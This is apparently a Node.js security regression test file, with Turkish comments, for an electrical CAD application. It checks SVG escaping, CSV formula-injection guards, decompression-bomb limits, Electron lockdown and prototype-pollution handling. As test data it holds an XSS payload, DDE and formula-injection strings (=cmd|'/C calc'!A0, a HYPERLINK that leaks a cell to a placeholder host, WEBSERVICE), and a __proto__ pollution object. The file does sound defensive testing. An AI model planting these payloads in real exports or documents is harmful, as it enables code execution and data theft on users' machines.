// r6-guvenlik: güvenlik gözden geçirmesinin gerileme sınamaları. docs/features/guvenlik-sertlestirme.md
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import { zipSync, deflateSync, strToU8 } from 'three/examples/jsm/libs/fflate.module.js';
import { csvSafe, csvUnguard, isFormulaRisk } from '../src/csvsafe.js';
import { inflateLimited } from '../src/inflatesafe.js';
import { toCsv as xToCsv, parseCsv as xParseCsv } from '../src/xlsx.js';
import { toCsv as pToCsv, parseCsv as pParseCsv } from '../src/prices.js';
import { toTsv, parseTsv } from '../src/ui/grid.js';
import { tccSvg } from '../src/selectivity.js';
import { exportSvg } from '../src/exporters.js';
import { CadDocument } from '../src/document.js';
import { decodeVcad } from '../src/vcadfile.js';

const require = createRequire(import.meta.url);
const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const sec = require('../electron/security.cjs');
const plat = require('../electron/platform.cjs');
const HOSTILE = '"/><img src=x onerror=alert(1)><script>alert(1)</script>';
const noMarkup = (svg) => { assert.doesNotMatch(svg, /<img|<script|<b\b/i); assert.doesNotMatch(svg, /"[^"<>]*"\s*\/>\s*<img/i); };

test('TCC grafiği: cihaz etiketi ve rengi işaretleme olarak girmez (panelde innerHTML, dosyada SVG)', () => {
  for (const dev of [{ kind: 'mcb', curve: 'C', In: 16 }, { kind: 'mccb', In: 250 }]) {
    const svg = tccSvg([{ dev, label: 'F1 ' + HOSTILE, color: '#ff0000' + HOSTILE }], { Ik: 6000 });
    noMarkup(svg);
    assert.match(svg, /F1 &quot;\/&gt;&lt;img/);
  }
});

test('SVG dışa aktarma: .vcad içindeki katman adı, katman rengi, varlık rengi ve metin işaretleme olmaz', () => {
  const doc = new CadDocument();
  doc.loadNative({ format: 'voltcad', version: 2, units: 4,
    layers: [{ name: 'A' + HOSTILE, color: '#ff0000' + HOSTILE }],
    entities: [
      { type: 'LINE', layer: 'A' + HOSTILE, p1: [0, 0], p2: [10, 0], start: { x: 0, y: 0 }, end: { x: 10, y: 0 }, startPoint: { x: 0, y: 0 }, endPoint: { x: 10, y: 0 } },
      { type: 'LINE', layer: '0', color: 'red' + HOSTILE, start: { x: 0, y: 1 }, end: { x: 10, y: 0 }, startPoint: { x: 0, y: 1 }, endPoint: { x: 10, y: 0 } },
      { type: 'TEXT', layer: '0', text: 'T' + HOSTILE, startPoint: { x: 0, y: 0 }, textHeight: 2 },
    ] });
  // yükleyici rengi süzse bile dışa aktarıcı kendi başına güvenli olmalı
  for (const L of doc.layers.values()) L.color = '#ff0000' + HOSTILE;
  for (const it of doc.items.values()) for (const p of it.prims) { if (p.t !== 'text') p.color = 'red' + HOSTILE; else p.wf = '0.5) ' + HOSTILE; }
  const svg = exportSvg(doc);
  assert.match(svg, /<path /);
  assert.match(svg, /<text /);
  noMarkup(svg);
});

const RISKY = ['=HYPERLINK("http://x/?"&A1;"tıkla")', "=cmd|'/C calc'!A0", '@SUM(1+1)*2', '+WEBSERVICE("http://x")', '-2+3+cmd|\' /C calc\'!A0', '\t=IMPORTXML(A1)', "='\\\\sunucu\\pay\\[a.xlsx]S'!A1", '=1+WEBSERVICE ("x")'];
const LEGIT = ['-5,2', '+24V', '+24V (DC)', '-Q1', '-Q1(ana)', '=A1+B2-K1', '-X1:3', '=+-', '@ofis', 'F(1)', 'a|b', '-Q1 dikkat!', '+/-10%', "'tırnak", ''];
test('CSV formül koruması: tehlikeli metin etkisizleşir, elektrik etiketleri ve sayılar aynen kalır', () => {
  for (const s of RISKY) { assert.equal(csvSafe(s), "'" + s, s); assert.equal(csvUnguard(csvSafe(s)), s); }
  for (const s of LEGIT) { assert.equal(csvSafe(s), s); assert.equal(csvUnguard(s), s); }
  assert.equal(csvSafe(-5), '-5');
  assert.equal(csvSafe(null), '');
  const long = '=' + ' '.repeat(200000) + 'a'.repeat(200000);
  const t0 = Date.now(); isFormulaRisk(long); assert.ok(Date.now() - t0 < 2000, 'karesel süre yok');
});
test('CSV / TSV yazıcıları korur, kendi okuyucularımız özgün metni geri verir', () => {
  const rows = [['ad', 'x'], ...RISKY.map((s) => [s, '1'])];
  for (const [w, r] of [[xToCsv, (s) => xParseCsv(s, ';')], [pToCsv, (s) => pParseCsv(s, ';')], [toTsv, parseTsv]]) {
    const txt = w(rows);
    assert.ok(txt.includes("'=cmd|"));
    assert.deepEqual(r(txt).map((x) => x[0]), rows.map((x) => x[0]));
  }
});
test('Kaynak denetimi: her elle yazılmış CSV hücresi csvSafe kullanır', () => {
  const bad = [];
  (function walk(d) {
    for (const e of fs.readdirSync(d, { withFileTypes: true })) {
      const p = path.join(d, e.name);
      if (e.isDirectory()) { if (e.name !== 'locales') walk(p); continue; }
      if (!e.name.endsWith('.js')) continue;
      fs.readFileSync(p, 'utf8').split('\n').forEach((l, i) => { if (/String\(\w+( \?\? '')?\)\.replace\(\/"\/g, '""'\)/.test(l)) bad.push(`${path.relative(ROOT, p)}:${i + 1}`); });
    }
  })(path.join(ROOT, 'src'));
  assert.deepEqual(bad, []);
});

test('Sınırlı deflate: sınırın üstü reddedilir, altı aynen açılır', () => {
  const big = deflateSync(new Uint8Array(40 * 1024 * 1024));
  assert.throws(() => inflateLimited(big, 1024 * 1024), /inflate-limit/);
  const src = new Uint8Array(3e6).map((_, i) => (i * 31) ^ (i >> 7));
  const z = deflateSync(src);
  assert.deepEqual(Buffer.compare(Buffer.from(inflateLimited(z, src.length)), Buffer.from(src)), 0);
  assert.throws(() => inflateLimited(z, src.length - 1), /inflate-limit/);
});
test('.vcad: aynı ağ girdisine binlerce başvuru belleği çoğaltmaz', () => {
  const N = 3000, one = 256 * 1024; // çoğalsaydı ~1 GB dizgi
  const zip = zipSync({ 'project.json': strToU8(JSON.stringify({ format: 'voltcad', version: 2, entities: Array.from({ length: N }, () => ({ type: 'VSOLID', mesh: 'vcad-mesh:mesh/1.vcm', brep: 'vcad-brep:brep/1.brep#bin' })) })), 'mesh/1.vcm': new Uint8Array(one).fill(7), 'brep/1.brep': new Uint8Array(one).fill(9) });
  const h0 = process.memoryUsage().heapUsed;
  const { obj } = decodeVcad(zip);
  assert.equal(obj.entities.length, N);
  assert.ok(obj.entities[N - 1].mesh.startsWith('vcm1:'));
  assert.ok(obj.entities[N - 1].brep.startsWith('ocb1:'));
  assert.ok(process.memoryUsage().heapUsed - h0 < 200 * 1024 * 1024);
});

test('Electron: yazım denetimi sözlüğü indirilmez, WebRTC doğrudan UDP kapalı, tek köken app://local', () => {
  let on = true, pol = null;
  assert.equal(sec.disableSpellcheck({ setSpellCheckerEnabled: (v) => { on = v; } }), true);
  assert.equal(on, false);
  sec.lockWebContents({ on() {}, setWindowOpenHandler() {}, setWebRTCIPHandlingPolicy: (p) => { pol = p; } });
  assert.equal(pol, 'disable_non_proxied_udp');
  const main = fs.readFileSync(path.join(ROOT, 'electron/main.cjs'), 'utf8'), plot = fs.readFileSync(path.join(ROOT, 'electron/ipc/plot.cjs'), 'utf8');
  for (const src of [main, plot]) for (const m of src.matchAll(/webPreferences: \{([^}]*)\}/g)) assert.match(m[1], /spellcheck: false/);
  assert.match(main, /sec\.disableSpellcheck\(session\.defaultSession\)/);
  assert.ok(plat.resolveAppPath('/d', 'app://local/index.html', 'linux'));
  for (const u of ['app://baska/index.html', 'app://local.evil/index.html', 'file:///index.html', 'app://local:8080/index.html']) assert.equal(plat.resolveAppPath('/d', u, 'linux'), null, u);
});
test('Aydınlatma varsayılan tablosu: JSON\'daki __proto__ / constructor anahtarı sonuca karışmaz', async () => {
  const { defaultsTable } = await import('../src/light/energy.js');
  const r = defaultsTable(JSON.parse('{"__proto__":{"kirli":1},"constructor":{"prototype":{"kirli":1}},"yeni":2}'));
  assert.equal(r.kirli, undefined);
  assert.equal(r.yeni, 2);
  assert.equal(r.constructor, Object);
  assert.equal({}.kirli, undefined);
});

// ---------------------------------------------------------------- bağımsız inceleme (r6)
test('CSV koruması kayıpsız: özgün metin kesme işaretiyle başlasa da gidiş dönüşte değişmez', () => {
  for (const s of ["'=F(1)", "''=SUM(A1)", "'''-cmd|x", "'@SUM(1)", "'tırnak", "''", "'"]) {
    assert.equal(csvUnguard(csvSafe(s)), s, s);
    assert.deepEqual(parseTsv(toTsv([['a', s]])), [['a', s]], s);
    assert.deepEqual(xParseCsv(xToCsv([['a', s]]), ';'), [['a', s]], s);
  }
  assert.equal(csvUnguard("'=F(1)"), '=F(1)'); // önekli hücre
});
test('CSV koruması: LibreOffice dış dosya başvurusu ve tam genişlikte parantez', () => {
  for (const s of ["='file:///C:/gizli.ods'#$S.A1", "='a.ods'#S.A1", '=WEBSERVICE\uff08"x"\uff09', '=A1&"http://x"']) assert.equal(csvSafe(s), "'" + s, s);
});
test('Seçicilik tablosu: korunan cihaz adı kendi okuyucusunda özgün haline döner', async () => {
  const { selectivityCsv, parseCsv } = await import('../src/tcc/tables.js');
  const up = '-Q1 Giriş (ana)';
  const txt = selectivityCsv([{ up, down: '-F1', Is_kA: 4.5, total: false, backup_kA: null, source: '', date: '' }]);
  assert.ok(txt.includes("'" + up));
  assert.equal(parseCsv(txt).rows[1][0], up);
});
test('UGR / parıltı CSV başlığı: fotometri dosyasından gelen ad formül olmaz, hücreyi bölmez', async () => {
  const { luminanceTableCsv, ugrTableCsv } = await import('../src/light/glare.js');
  const title = '=HYPERLINK("http://x";"a")';
  const lt = luminanceTableCsv({ C: [0], gamma: [65], L: [[1]], max: 1, maxAt: null, limitFrom: 65, limit: null, over: 0 }, { title });
  const ut = ugrTableCsv({ S: 0.25, norm: 1000, actual: 1000, correction: 0, refl: [], rooms: [], cross: [], end: [], axis: null }, { title });
  for (const csv of [lt, ut]) {
    assert.ok(csv.slice(1).startsWith('"\'=HYPERLINK(""http'), csv.slice(0, 40));
    assert.equal(xParseCsv(csv, ';')[0][0], title);
  }
});
test('.vcad: aynı görüntüye farklı MIME ile binlerce başvuru belleği çoğaltmaz', () => {
  const N = 2000, one = 512 * 1024; // çoğalsaydı ~1,3 GB dizgi
  const zip = zipSync({ 'project.json': strToU8(JSON.stringify({ format: 'voltcad', version: 2, entities: Array.from({ length: N }, (_, i) => ({ type: 'IMAGE', _src: `vcad-media:media/1.png#image/x${i}` })) })), 'media/1.png': new Uint8Array(one).fill(7) });
  const h0 = process.memoryUsage().heapUsed;
  const { obj, media } = decodeVcad(zip);
  assert.equal(media, N);
  assert.ok(obj.entities[N - 1]._src.startsWith(`data:image/x${N - 1};base64,Bwc`));
  assert.ok(process.memoryUsage().heapUsed - h0 < 200 * 1024 * 1024);
});
test('gzip akışı sınırlı: sürüm geçmişi, bulut zarfı ve OCCT paketi sınırsız açılmaz', async () => {
  const { decompressLimited, STREAM_LIMITS } = await import('../src/streamlimit.js');
  const { gzipSync } = await import('node:zlib');
  const z = gzipSync(Buffer.alloc(8 * 1024 * 1024, 65));
  assert.equal((await decompressLimited(z, 'gzip', 8 * 1024 * 1024)).length, 8 * 1024 * 1024);
  await assert.rejects(decompressLimited(z, 'gzip', 8 * 1024 * 1024 - 1), /inflate-limit/);
  await assert.rejects(decompressLimited(z.subarray(0, z.length - 20), 'gzip'));
  assert.ok(STREAM_LIMITS.data >= 512 * 1024 * 1024);
  for (const f of ['src/histstore.js', 'src/cloud/crypto.js', 'src/brep/fetcher.js']) assert.doesNotMatch(fs.readFileSync(path.join(ROOT, f), 'utf8'), /(?:streamBytes\([^)]*|pipeThrough\(new )(?:globalThis\.)?(?:DecompressionStream|DS)/, f);
});
